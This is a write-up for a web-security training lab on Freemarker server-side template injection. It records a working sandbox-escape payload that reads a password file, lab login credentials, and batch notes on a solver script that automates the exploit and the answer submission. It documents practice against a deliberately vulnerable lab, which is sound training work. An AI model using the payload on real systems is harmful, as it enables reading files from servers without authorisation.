# SSTI Lab 6 — Server-Side Template Injection in a Sandboxed Environment

- **Lab Name:** Server-side template injection in a sandboxed environment
- **Vulnerability Type:** Server-side template injection (Freemarker sandbox escape)
- **Difficulty:** Practitioner
- **Status:** NOT SOLVED — answer found 27 Nov 2026, stored answer REJECTED on the fresh instance (29 Nov 2026)

## Solution (answer found 27 Nov 2026)

Logged in as content-manager, edited the product description template with
the Freemarker payload:

```
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/home/carlos/my_password.txt').toURL().openStream().readAllBytes()?join(" ")}
```

The product page rendered the file contents as decimal ASCII code points
(`103 48 55 51 108 110 54 97 99 105 52 106 107 121 97 99 110 97 51 118`)
→ carlos's password `g073ln6aci4jkyacna3v`.

- Stored answer (27 Nov instance): carlos's password `g073ln6aci4jkyacna3v`
- Saved in: `~/workspace/your_files/portswigger-ssti-answers-2026-11-27.md`

## Batch A submit attempt — 29 Nov 2026 ~03:20 PKT (REJECTED)

Fresh instance launched 03:16–03:19 PKT:
`https://0a02005704323019809cc77800c700b3.web-security-academy.net/`
(health-check GET / → 200, "Not solved").

`POST /submitSolution` (form-urlencoded `answer=g073ln6aci4jkyacna3v`)
returned **200 `{"correct":false}`**, and a fresh GET / showed no solve
banner.

## Practical Explanation

Carlos's password in `/home/carlos/my_password.txt` is a **per-instance
value**: each fresh instance generates a different password. The stored
password was read from the 27 Nov instance and does not transfer to a new
one. The submit mechanism itself works fine (the endpoint returned a clean
`correct:false`).

## Lessons Learned

- Stored answers that are per-instance generated values (passwords,
  secrets, hostnames) do NOT survive a re-launch. The 27 Nov assumption
  that "the 11 stored answers are still valid values" is disproven for
  fresh instances — at least for this lab.
- The correct fix is to **re-derive the password on the fresh instance**
  (log in as content-manager, run the same Freemarker file-read payload,
  decode the decimal ASCII) and submit the fresh value.

## Next Step

Re-launch fresh, re-derive carlos's password on that instance, submit the
fresh value. Do NOT re-submit the 27 Nov password.

## Batch B2 — solver script prepared 29 Nov 2026 ~05:10 PKT (not yet run)

Solver: `~/workspace/scripts/ps-b2-ssti6.py`
Run: `python3 ~/workspace/scripts/ps-b2-ssti6.py <fresh-instance-url>`

What it does, end to end on the fresh instance:
1. Health-checks GET / (expects 200, "Not solved").
2. Logs in as `content-manager:C0nt3ntM4n4g3r` (lab-supplied credentials,
   confirmed against PortSwigger's published solution and the Lab 3
   write-up, which records the same shop app and editor endpoint).
3. Opens the template editor at `/product/template?productId=<id>`, parses
   the edit form from the live HTML (textarea name, csrf token, save
   action — discovered, not hard-coded, with `action=save` per the Lab 3
   write-up as the expected value) and saves the Freemarker sandbox-bypass
   payload from the 27 Nov method.
4. Reads the product page, finds the rendered decimal-ASCII run
   (e.g. "103 48 ..."), strips any trailing newline byte, and decodes it
   to the FRESH password — the stored 27 Nov value is never submitted
   (it is not present in the script at all).
5. Submits the fresh password via `POST /submitSolution`
   (form-urlencoded `answer=<fresh password>`) and verifies the
   "Congratulations" banner on GET / before printing SOLVED.

Notes: the script tries each productId found on the home page in turn
until one renders the password. Debug HTML is dumped to
`~/workspace/logs/b2-ssti6-*.html`. Awaiting a fresh instance URL to run.

### Batch B2 — result 29 Nov 2026 ~05:30 PKT: SOLVED (banner verified twice)

Fresh instance `0abc001b0434f04380414e0800230091` (launched 05:10–05:14 PKT).
First run FAILED: the template save POST returned HTTP 404 for every
productId 1–20. Same root cause as Lab 5: the live editor form's submit
button is named **`template-action`** (values `preview` / `save`), and
the script only parsed `<input>` tags, so no save field was ever sent.
Fix: the form parser now also reads `<button>` name/value pairs and
sends `template-action=save`. Re-run: productId=1 save POST → HTTP 200;
the Freemarker payload rendered carlos's password as decimal ASCII on
the product page, decoded to the fresh password
`hh48soe2tn2wmw005xod`; POST /submitSolution → `{"correct":true}` and
the "Congratulations" banner was verified by the script and again by an
independent GET / at ~05:31 PKT. (Correction to the prep note above: the
save field is `template-action=save`, not `action=save`.) The stored
27 Nov password was never submitted — it is not in the script at all.
